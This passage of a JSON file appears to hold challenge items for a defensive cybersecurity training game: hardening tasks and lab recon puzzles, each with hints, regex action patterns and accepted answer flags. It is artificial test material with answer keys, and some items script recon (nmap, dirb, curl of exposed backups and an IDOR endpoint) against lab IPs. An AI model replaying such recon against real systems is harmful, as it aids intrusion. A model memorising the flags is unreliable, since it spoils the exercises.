      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Quad-Stage Elite Boss (JWT -> XOR -> Rev -> B64)",
      "prompt": "[CRYPTO BOSS] Combine 4 offline tools on this live artifact! JWT: \"eyJhbGciOiJFZERTQSIsInRpZXIiOiJFTElURSJ9.eyJvcCI6IkNURi0xMDAiLCJwYXlsb2FkIjoiMTYgNjEgMWUgN2EgN2YgNjUgMWYgNzcgNTggNmUgN2IgNjIgNDkgNjUgNzkgN2QgN2EgNjEgNzkgN2UgNjEgN2QgNDQgN2IgNmQgNjUgMWUgN2QgMTggNjEgNDMgN2QifQ.verified\". Chain: jwtdec -> xor 0x2F <payload> -> rev -> b64dec!",
      "answers": [
        "fs{grandmaster_100_boss}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: jwtdec <tok> -> xor 0x2F <payload> -> rev <out> -> b64dec <out>",
      "toolHint": "jwtdec",
      "lesson": "Multi-stage cryptographic recovery proves disciplined end-to-end blue-team analytical skill!"
    },
    {
      "num": 101,
      "id": "CTF-101",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Account Defense",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Phishing-Resistant FIDO2 MFA Upgrade",
      "prompt": "[⚡ LIVE ACTION] AiTM phishing proxies intercept SMS & TOTP codes. Upgrade operator authentication to hardware-bound FIDO2/WebAuthn passkeys LIVE via \"patch mfa fido2\"!",
      "answers": [
        "fs{patch_mfa_fido2}"
      ],
      "actionPatterns": [
        "^patch\\s+mfa\\s+fido2$"
      ],
      "actionExample": "patch mfa fido2",
      "hint": "Execute live command: patch mfa fido2",
      "toolHint": "patch",
      "lesson": "FIDO2/WebAuthn cryptographically binds login to the real TLS domain, defeating phishing proxies completely."
    },
    {
      "num": 102,
      "id": "CTF-102",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Database Defense",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Live PostgreSQL Loopback Binding Hardening",
      "prompt": "[⚡ LIVE ACTION] Run \"ss -tulnp\" — PostgreSQL is exposed publicly on 0.0.0.0:5432! Bind it strictly to 127.0.0.1 LIVE via \"patch postgres bind=127.0.0.1\"!",
      "answers": [
        "fs{patch_pg_bind}"
      ],
      "actionPatterns": [
        "^patch\\s+postgres\\s+bind=127\\.0\\.0\\.1$"
      ],
      "actionExample": "patch postgres bind=127.0.0.1",
      "hint": "Step 1: ss -tulnp  |  Step 2: patch postgres bind=127.0.0.1",
      "toolHint": "patch",
      "lesson": "Binding databases strictly to 127.0.0.1 or a private WireGuard interface eliminates direct internet DB attacks."
    },
    {
      "num": 103,
      "id": "CTF-103",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Webserver Defense",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Exposed .git Directory Block",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl http://10.10.50.90/.git/HEAD\" — private repo metadata is publicly readable! Seal dot-directories LIVE via \"patch nginx deny-git\"!",
      "answers": [
        "fs{git_head_exposed_90}",
        "fs{patch_nginx_denygit}"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+deny-git$"
      ],
      "actionExample": "patch nginx deny-git",
      "hint": "Step 1: curl http://10.10.50.90/.git/HEAD  |  Step 2: patch nginx deny-git",
      "toolHint": "patch",
      "lesson": "Always deny public HTTP access to hidden dotfiles (/.git) and never deploy .git folders to webroot."
    },
    {
      "num": 104,
      "id": "CTF-104",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Account Defense",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Live SIM-Swap SMS 2FA Elimination",
      "prompt": "[⚡ LIVE ACTION] Eliminate carrier SIM-swap account hijacking by replacing SMS 2FA with TOTP/FIDO2 LIVE via \"patch sim-swap totp-fido2\"!",
      "answers": [
        "fs{patch_simswap}"
      ],
      "actionPatterns": [
        "^patch\\s+sim-swap\\s+totp-fido2$"
      ],
      "actionExample": "patch sim-swap totp-fido2",
      "hint": "Execute live command: patch sim-swap totp-fido2",
      "toolHint": "patch",
      "lesson": "Never rely on SMS as primary 2FA for banking, email, or developer accounts — use hardware FIDO2 or TOTP."
    },
    {
      "num": 105,
      "id": "CTF-105",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Backup Defense",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Live Ransomware-Proof Immutable 3-2-1 Lock",
      "prompt": "[⚡ LIVE ACTION] Lock offsite 3-2-1 backups into append-only WORM immutable storage so ransomware cannot wipe snapshots LIVE via \"patch backup immutable\"!",
      "answers": [
        "fs{patch_backup_worm}"
      ],
      "actionPatterns": [
        "^patch\\s+backup\\s+immutable$"
      ],
      "actionExample": "patch backup immutable",
      "hint": "Execute live command: patch backup immutable",
      "toolHint": "patch",
      "lesson": "Immutable/air-gapped 3-2-1 backups guarantee clean recovery from ransomware without ever paying extortion."
    },
    {
      "num": 106,
      "id": "CTF-106",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Database Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live PostgreSQL SCRAM-SHA-256 Upgrade",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/postgresql/pg_hba.conf\" (\"cat /etc/postgresql/pg_hba.conf\") — legacy md5 auth is active! Upgrade LIVE via \"patch postgres scram-sha-256\"!",
      "answers": [
        "fs{pg_scram_256}",
        "fs{patch_pg_scram}"
      ],
      "actionPatterns": [
        "^patch\\s+postgres\\s+scram-sha-256$"
      ],
      "actionExample": "patch postgres scram-sha-256",
      "hint": "Step 1: cat /etc/postgresql/pg_hba.conf  |  Step 2: patch postgres scram-sha-256",
      "toolHint": "patch",
      "lesson": "Enforcing scram-sha-256 plus hostssl in pg_hba.conf protects database credentials cleanly."
    },
    {
      "num": 107,
      "id": "CTF-107",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Webserver Defense",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Live Nginx Edge Rate-Limiting Deployment",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/nginx/nginx.conf\" — limit_req_zone is missing! Deploy per-IP edge rate limiting LIVE via \"patch nginx rate-limit\"!",
      "answers": [
        "fs{patch_nginx_ratelimit}"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+rate-limit$"
      ],
      "actionExample": "patch nginx rate-limit",
      "hint": "Execute live command: patch nginx rate-limit",
      "toolHint": "patch",
      "lesson": "Pairing limit_req_zone with burst/nodelay stops brute-force floods before requests ever reach your database."
    },
    {
      "num": 108,
      "id": "CTF-108",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Account Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live Rogue OAuth Connected Apps Revocation",
      "prompt": "[⚡ LIVE ACTION] A trojanized third-party analytics app retained OAuth refresh tokens after a password reset! Revoke rogue OAuth tokens LIVE via \"patch oauth revoke-apps\"!",
      "answers": [
        "fs{patch_oauth_revoke}"
      ],
      "actionPatterns": [
        "^patch\\s+oauth\\s+revoke-apps$"
      ],
      "actionExample": "patch oauth revoke-apps",
      "hint": "Execute live command: patch oauth revoke-apps",
      "toolHint": "patch",
      "lesson": "After any account compromise, rotate passwords, log out all sessions, AND revoke every untrusted OAuth app!"
    },
    {
      "num": 109,
      "id": "CTF-109",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Anti-Scam Defense",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Live DMARC Reject Email Spoofing Lock",
      "prompt": "[⚡ LIVE ACTION] Enforce strict DMARC p=reject + SPF/DKIM alignment to block CEO/vendor BEC spoofing LIVE via \"patch email dmarc=reject\"!",
      "answers": [
        "fs{patch_email_dmarc}"
      ],
      "actionPatterns": [
        "^patch\\s+email\\s+dmarc=reject$"
      ],
      "actionExample": "patch email dmarc=reject",
      "hint": "Execute live command: patch email dmarc=reject",
      "toolHint": "patch",
      "lesson": "Always verify urgent payment changes via out-of-band phone callback AND enforce DMARC p=reject."
    },
    {
      "num": 110,
      "id": "CTF-110",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "Database Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Live Redis Loopback Bind Lock",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/redis/redis.conf\" (\"cat /etc/redis/redis.conf\") — Redis is bound to 0.0.0.0:6379! Bind it strictly to loopback LIVE via \"patch redis bind=127.0.0.1\"!",
      "answers": [
        "fs{redis_bind_loopback}",
        "fs{patch_redis_bind}"
      ],
      "actionPatterns": [
        "^patch\\s+redis\\s+bind=127\\.0\\.0\\.1$"
      ],
      "actionExample": "patch redis bind=127.0.0.1",
      "hint": "Step 1: cat /etc/redis/redis.conf  |  Step 2: patch redis bind=127.0.0.1",
      "toolHint": "patch",
      "lesson": "Unauthenticated Redis on 0.0.0.0:6379 is hijacked within minutes — always bind to 127.0.0.1."
    },
    {
      "num": 111,
      "id": "CTF-111",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Webserver Defense",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Uploads PHP Execution Block",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/etc/nginx/nginx.conf\" — /uploads/ forwards files to PHP FastCGI (webshell RCE risk!). Disable script execution in /uploads/ LIVE via \"patch nginx no-exec-uploads\"!",
      "answers": [
        "fs{patch_nginx_noexec}"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+no-exec-uploads$"
      ],
      "actionExample": "patch nginx no-exec-uploads",
      "hint": "Step 1: cat /etc/nginx/nginx.conf  |  Step 2: patch nginx no-exec-uploads",
      "toolHint": "patch",
      "lesson": "Serve user uploads strictly as static files outside webroot with script execution completely disabled."
    },
    {
      "num": 112,
      "id": "CTF-112",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Database Defense",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live Redis ACL & requirepass Lock",
      "prompt": "[⚡ LIVE ACTION] In \"/etc/redis/redis.conf\", requirepass is commented out! Enforce strong Redis ACL authentication LIVE via \"patch redis requirepass=on\"!",
      "answers": [
        "fs{patch_redis_pass}"
      ],
      "actionPatterns": [
        "^patch\\s+redis\\s+requirepass(=on)?$"
      ],
      "actionExample": "patch redis requirepass=on",
      "hint": "Execute live command: patch redis requirepass=on",
      "toolHint": "patch",
      "lesson": "Enable Redis requirepass/ACLs and disable dangerous commands like FLUSHALL and CONFIG."
    },
    {
      "num": 113,
      "id": "CTF-113",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Account Defense",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Infostealer Session Cookie Revocation",
      "prompt": "[⚡ LIVE ACTION] An infostealer hijacked active browser session cookies! Invalidate all active session tokens globally LIVE via \"patch session revoke-all\"!",
      "answers": [
        "fs{patch_session_revoke}"
      ],
      "actionPatterns": [
        "^patch\\s+session\\s+revoke-all$"
      ],
      "actionExample": "patch session revoke-all",
      "hint": "Execute live command: patch session revoke-all",
      "toolHint": "patch",
      "lesson": "Reinstalling clean OS + signing out ALL active sessions + rotating credentials defeats cookie infostealers."
    },
    {
      "num": 114,
      "id": "CTF-114",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Web Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Live XML Parser DTD Disabling",
      "prompt": "[⚡ LIVE ACTION] Earlier \"grep ENTITY /var/log/waf.log\" caught an XXE attack! Disable external DTD resolution in the XML parser LIVE via \"patch xml disable-dtd\"!",
      "answers": [
        "fs{patch_xml_nodtd}"
      ],
      "actionPatterns": [
        "^patch\\s+xml\\s+disable-dtd$"
      ],
      "actionExample": "patch xml disable-dtd",
      "hint": "Execute live command: patch xml disable-dtd",
      "toolHint": "patch",
      "lesson": "Disabling DTD/DOCTYPE declarations in XML parsers eliminates XXE file-disclosure bugs completely."
    },
    {
      "num": 115,
      "id": "CTF-115",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "AppSec Defense",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Live Second-Order SQLi Parameterization",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/opt/app/sql_report.py\" (\"cat /opt/app/sql_report.py\") — nightly_report() concatenates DB values into raw SQL! Convert it to parameterized queries LIVE via \"patch sql parameterized\"!",
      "answers": [
        "fs{sql_param_safe}",
        "fs{patch_sql_param}"
      ],
      "actionPatterns": [
        "^patch\\s+sql\\s+parameterized$"
      ],
      "actionExample": "patch sql parameterized",
      "hint": "Step 1: cat /opt/app/sql_report.py  |  Step 2: patch sql parameterized",
      "toolHint": "patch",
      "lesson": "Treat data read back from your own database as untrusted and parameterize every SQL statement."
    },
    {
      "num": 116,
      "id": "CTF-116",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Database Defense",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live Database TDE + KMS Key Separation",
      "prompt": "[⚡ LIVE ACTION] Protect raw volume snapshots and physical backups with Transparent Data Encryption backed by a separate KMS/HSM LIVE via \"patch db tde-kms\"!",
      "answers": [
        "fs{patch_db_tdekms}"
      ],
      "actionPatterns": [
        "^patch\\s+db\\s+tde-kms$"
      ],
      "actionExample": "patch db tde-kms",
      "hint": "Execute live command: patch db tde-kms",
      "toolHint": "patch",
      "lesson": "Separating KMS encryption keys from encrypted database backups renders stolen disk snapshots unreadable."
    },
    {
      "num": 117,
      "id": "CTF-117",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Cloud & IAM",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live Just-In-Time (JIT) Admin Elevation",
      "prompt": "[⚡ LIVE ACTION] Eliminate 24/7 standing Administrator roles by enforcing time-bound Just-In-Time elevation LIVE via \"patch iam jit\"!",
      "answers": [
        "fs{patch_iam_jit}"
      ],
      "actionPatterns": [
        "^patch\\s+iam\\s+jit$"
      ],
      "actionExample": "patch iam jit",
      "hint": "Execute live command: patch iam jit",
      "toolHint": "patch",
      "lesson": "JIT elevation shrinks standing privilege exposure from 365 days/year down to minutes."
    },
    {
      "num": 118,
      "id": "CTF-118",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Web & AppSec",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live Payment Webhook HMAC Verification",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/opt/app/stripe_hook.js\" (\"cat /opt/app/stripe_hook.js\") — Stripe-Signature is unchecked! Enforce raw-body timingSafeEqual HMAC verification LIVE via \"patch webhook hmac-verify\"!",
      "answers": [
        "fs{patch_webhook_hmac}"
      ],
      "actionPatterns": [
        "^patch\\s+webhook\\s+hmac-verify$"
      ],
      "actionExample": "patch webhook hmac-verify",
      "hint": "Step 1: cat /opt/app/stripe_hook.js  |  Step 2: patch webhook hmac-verify",
      "toolHint": "patch",
      "lesson": "Verify raw-body HMAC signatures with constant-time comparison and replay timestamp windows."
    },
    {
      "num": 119,
      "id": "CTF-119",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Web & AppSec",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Live TOCTOU Giftcard Race Condition Lock",
      "prompt": "[⚡ LIVE ACTION] In \"/opt/app/stripe_hook.js\", /redeem-giftcard suffers a concurrent double-spend race! Add atomic conditional row locking LIVE via \"patch race atomic-tx\"!",
      "answers": [
        "fs{patch_race_atomic}"
      ],
      "actionPatterns": [
        "^patch\\s+race\\s+atomic-tx$"
      ],
      "actionExample": "patch race atomic-tx",
      "hint": "Execute live command: patch race atomic-tx",
      "toolHint": "patch",
      "lesson": "Database-level unique constraints or atomic conditional UPDATE ... WHERE used=false prevent double-spend races."
    },
    {
      "num": 120,
      "id": "CTF-120",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Blue Team Ops",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Live Infected Endpoint EDR Network Isolation",
      "prompt": "[⚡ LIVE ACTION] EDR sensor on lab-soc-10 flagged active certutil staging! Isolate the host while preserving RAM & EDR telemetry LIVE via \"isolate lab-soc-10\"!",
      "answers": [
        "fs{isolated_lab_soc_10}"
      ],
      "actionPatterns": [
        "^(isolate|patch\\s+edr\\s+isolate)\\s*(lab-soc-10|10\\.10\\.60\\.55)?$"
      ],
      "actionExample": "isolate lab-soc-10",
      "hint": "Execute live command: isolate lab-soc-10",
      "toolHint": "isolate",
      "lesson": "EDR host isolation cuts attacker C2 and lateral spread instantly without destroying volatile memory evidence."
    },
    {
      "num": 121,
      "id": "CTF-121",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Cyber Range // lab-vault-01",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Box #1 Stage 1: Nmap + Dirb + Robots Recon",
      "prompt": "[WEB RECON] Target [10.10.14.11 // lab-vault-01]: Run \"nmap 10.10.14.11\" -> \"dirb 10.10.14.11\" -> \"curl http://10.10.14.11/robots.txt\" to uncover the disallowed backup filename!",
      "answers": [
        "lab_vault_env.bak",
        "/backup/lab_vault_env.bak"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: nmap 10.10.14.11 -> curl http://10.10.14.11/robots.txt",
      "toolHint": "nmap",
      "lesson": "Never list sensitive backup paths in robots.txt; reconnaissance tools inspect robots.txt first."
    },
    {
      "num": 122,
      "id": "CTF-122",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Web",
      "domain": "Cyber Range // lab-vault-01",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Box #1 Stage 2: Live Curl Backup Extraction",
      "prompt": "[WEB RECON] Fetch the exposed backup live via \"curl http://10.10.14.11/backup/lab_vault_env.bak\" and decode VAULT_FOOTHOLD_B64 using \"b64dec\" to capture the user flag!",
      "answers": [
        "fs{vault_foothold_01}",
        "vault_foothold_01"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: curl http://10.10.14.11/backup/lab_vault_env.bak -> b64dec <token>",
      "toolHint": "curl",
      "lesson": "Backup files (.bak/.old/.swp) left inside webroots download raw secrets as plaintext."
    },
    {
      "num": 123,
      "id": "CTF-123",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Cyber Range // lab-vault-01",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Box #1 Stage 3: Live .env Permission Seal (chmod 400)",
      "prompt": "[⚡ LIVE ACTION] Inspect \"ls -la ~\" — your local \".env\" file is mode 0644! Seal it strictly to owner read-only (r--------) LIVE via \"chmod 400 ~/.env\"!",
      "answers": [
        "fs{env_locked_400}"
      ],
      "actionPatterns": [
        "^chmod\\s+0?400\\s+(~|\\$home|/home/analyst)?/?\\.env$"
      ],
      "actionExample": "chmod 400 ~/.env",
      "hint": "Execute live command: chmod 400 ~/.env",
      "toolHint": "chmod",
      "lesson": "Moving secrets outside webroot and locking them with chmod 400 prevents accidental disclosure."
    },
    {
      "num": 124,
      "id": "CTF-124",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Cyber Range // lab-api-03",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Box #2 Stage 1: Live Swagger API Enumeration",
      "prompt": "[WEB RECON] Target [10.10.20.22 // lab-api-03]: Run \"dirb 10.10.20.22\" then \"curl http://10.10.20.22/swagger.json\" to uncover the exposed internal API flag!",
      "answers": [
        "fs{swagger_leak_2022}",
        "/api/v1/internal/invoices"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: dirb 10.10.20.22 -> curl http://10.10.20.22/swagger.json",
      "toolHint": "curl",
      "lesson": "Disable public Swagger/OpenAPI documentation in production or require internal VPN authentication."
    },
    {
      "num": 125,
      "id": "CTF-125",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Cyber Range // lab-api-03",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Box #2 Stage 2: Live BOLA / IDOR Header Extraction",
      "prompt": "[WEB RECON] Probe \"curl -i http://10.10.20.22/api/v1/internal/invoices?id=1001\" — inspect the response header X-BOLA-Artifact-Hex and decode it with \"hex2txt\"!",
      "answers": [
        "fs{api_bola_patched}",
        "api_bola_patched"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: curl -i http://10.10.20.22/api/v1/internal/invoices?id=1001 -> hex2txt <hex>",
      "toolHint": "curl",
      "lesson": "Broken Object Level Authorization (OWASP API1) requires strict server-side tenant ownership checks."
    },
    {
      "num": 126,
      "id": "CTF-126",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Cyber Range // lab-api-03",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Box #2 Stage 3: Live JWT Audience Claim Pinning",
      "prompt": "[⚡ LIVE ACTION] Prevent cross-service JWT token replay against lab-api-03 by enforcing audience claim validation LIVE via \"patch jwt check-aud\"!",
      "answers": [
        "fs{patch_jwt_aud}"
      ],
      "actionPatterns": [
        "^patch\\s+jwt\\s+check-aud$"
      ],
      "actionExample": "patch jwt check-aud",
      "hint": "Execute live command: patch jwt check-aud",
      "toolHint": "patch",
      "lesson": "Always validate iss, aud, exp, and pinned cryptographic algorithms on every microservice."
    },
    {
      "num": 127,
      "id": "CTF-127",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Forensics",
      "domain": "Cyber Range // lab-cloud-05",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Box #3 Stage 1: Cloud IAM Wildcard Policy Audit",
      "prompt": "[FORENSICS LAB] Inspect \"cat lab_cloud_iam.json\" — find the overly permissive wildcard Action & extract its AuditFlag!",
      "answers": [
        "fs{iam_wildcard_s3}",
        "s3:*"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat lab_cloud_iam.json",
      "toolHint": "cat",
      "lesson": "Replace wildcard IAM permissions like s3:* on Resource:* with explicit least-privilege bucket ARNs."
    },
    {
      "num": 128,
      "id": "CTF-128",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Cyber Range // lab-cloud-05",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Box #3 Stage 2: Live SSRF IP Pinning Defense",
      "prompt": "[⚡ LIVE ACTION] Defeat DNS-rebinding SSRF bypasses (TTL=0 switching to 127.0.0.1) by resolving once and pinning the verified public IP LIVE via \"patch ssrf pin-ip\"!",
      "answers": [
        "fs{patch_ssrf_pinip}"
      ],
      "actionPatterns": [
        "^patch\\s+ssrf\\s+pin-ip$"
      ],
      "actionExample": "patch ssrf pin-ip",
      "hint": "Execute live command: patch ssrf pin-ip",
      "toolHint": "patch",
      "lesson": "Pinning the validated public IP in the outbound socket and blocking RFC1918/loopback CIDRs defeats DNS rebinding."
    },
    {
      "num": 129,
      "id": "CTF-129",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "Cyber Range // lab-cloud-05",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Box #3 Stage 3: XOR Cloud Recovery Keystream",
      "prompt": "[CRYPTO LAB] Decrypt lab-cloud-05's XORed IAM recovery artifact (key 0x3C): \"7a 6f 47 7f 70 73 69 78 63 66 79 6e 73 63 68 6e 69 6f 68 41\" via \"xor 0x3c <hex>\"!",
      "answers": [
        "fs{cloud_zero_trust}",
        "cloud_zero_trust"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: xor 0x3c <hex bytes>",
      "toolHint": "xor",
      "lesson": "Store cloud recovery secrets strictly inside hardware-backed KMS/HSM envelopes, never XOR blobs."
    },
    {
      "num": 130,
      "id": "CTF-130",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Cyber Range // lab-k8s-07",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Box #4 Stage 1: Live Privileged Pod Remediation",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/opt/app/k8s-pod.yaml\" (\"cat /opt/app/k8s-pod.yaml\") — privileged:true grants host root! Disable it LIVE via \"patch k8s privileged=false\"!",
      "answers": [
        "fs{patch_k8s_nopriv}"
      ],
      "actionPatterns": [
        "^patch\\s+k8s\\s+privileged=false$"
      ],
      "actionExample": "patch k8s privileged=false",
      "hint": "Step 1: cat /opt/app/k8s-pod.yaml  |  Step 2: patch k8s privileged=false",
      "toolHint": "patch",
      "lesson": "Enforce Kubernetes Pod Security Standards (Restricted) and forbid privileged containers."
    },
    {
      "num": 131,
      "id": "CTF-131",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Cyber Range // lab-k8s-07",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Box #4 Stage 2: Live HostPath Volume Removal",
      "prompt": "[⚡ LIVE ACTION] Inside \"/opt/app/k8s-pod.yaml\", hostPath: \"/\" mounts the node filesystem! Remove hostPath LIVE via \"patch k8s drop-hostpath\"!",
      "answers": [
        "fs{patch_k8s_nohostpath}"
      ],
      "actionPatterns": [
        "^patch\\s+k8s\\s+drop-hostpath$"
      ],
      "actionExample": "patch k8s drop-hostpath",
      "hint": "Execute live command: patch k8s drop-hostpath",
      "toolHint": "patch",
      "lesson": "Block hostPath mounts via admission policies so pods cannot read node /etc or kubelet keys."
    },
    {
      "num": 132,
      "id": "CTF-132",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Cyber Range // lab-k8s-07",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Box #4 Stage 3: Live Immutable RootFS Lock",
      "prompt": "[⚡ LIVE ACTION] Stop post-exploitation droppers inside lab-k8s-07 by enforcing readOnlyRootFilesystem LIVE via \"patch k8s readonly-rootfs\"!",
      "answers": [
        "fs{patch_k8s_rofs}"
      ],
      "actionPatterns": [
        "^patch\\s+k8s\\s+readonly-rootfs$"
      ],
      "actionExample": "patch k8s readonly-rootfs",
      "hint": "Execute live command: patch k8s readonly-rootfs",
      "toolHint": "patch",
      "lesson": "readOnlyRootFilesystem:true + runAsNonRoot:true breaks in-container webshell staging."
    },
    {
      "num": 133,
      "id": "CTF-133",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Cyber Range // lab-soc-10",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Box #5 Stage 1: EDR LOLBin Process Tree Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"cat lab_soc_edr.log\" — identify the abused Windows LOLBin spawned by w3wp.exe and capture its FS{...} tag!",
      "answers": [
        "fs{lolbin_certutil}",
        "certutil",
        "certutil.exe"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat lab_soc_edr.log",
      "toolHint": "cat",
      "lesson": "Monitoring LOLBins (certutil, mshta, curl/wget spawned by web servers) catches fileless staging early."
    },
    {
      "num": 134,
      "id": "CTF-134",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Cyber Range // lab-soc-10",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Box #5 Stage 2: Triple-Layer EDR Exfil Unwrap",
      "prompt": "[CRYPTO/DFIR LAB] From \"cat lab_soc_edr.log\", extract exfil_dns_hex and chain 3 offline tools: hex2txt -> rev -> b64dec to capture the flag!",
      "answers": [
        "fs{soc_apex_hunt}",
        "soc_apex_hunt"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: cat lab_soc_edr.log -> hex2txt <hex> -> rev <out> -> b64dec <out>",
      "toolHint": "hex2txt",
